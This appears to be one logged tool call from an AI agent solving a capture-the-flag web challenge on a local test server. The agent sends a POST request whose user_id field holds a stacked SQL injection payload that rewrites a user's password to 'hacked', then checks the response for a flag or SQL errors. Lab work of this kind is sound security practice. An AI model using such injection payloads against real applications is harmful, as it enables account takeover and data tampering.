# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用正确密码test配合注入payload提交修改请求，验证UPDATE语句是否执行并写入flag或触发异常响应

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应状态码/长度/内容差异判断SQL写入是否生效","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32804/password/test\", \"method\": \"POST\", \"post-params\": \"username=test\u0026user_id=10032'; UPDATE users SET password='hacked' WHERE user_id=10032--\u0026password=test\", \"redirect-times\": 0, \"keyword\": \"flag\", \"regexp-match\": \"(flag\\\\{|success|changed|updated|hacked|error|SQL|Incorrect)\", \"show-request\": \"yes\", \"timeout\": 10}","human_readable_thought":"用正确密码test配合注入payload提交修改请求，验证UPDATE语句是否执行并写入flag或触发异常响应","identifier":"sqli_password_update_write_test","next_movements":[{"id":"try_password_change_sqli","op":"done"},{"id":"sqli_extract_schema_flag","op":"done"}]}
```

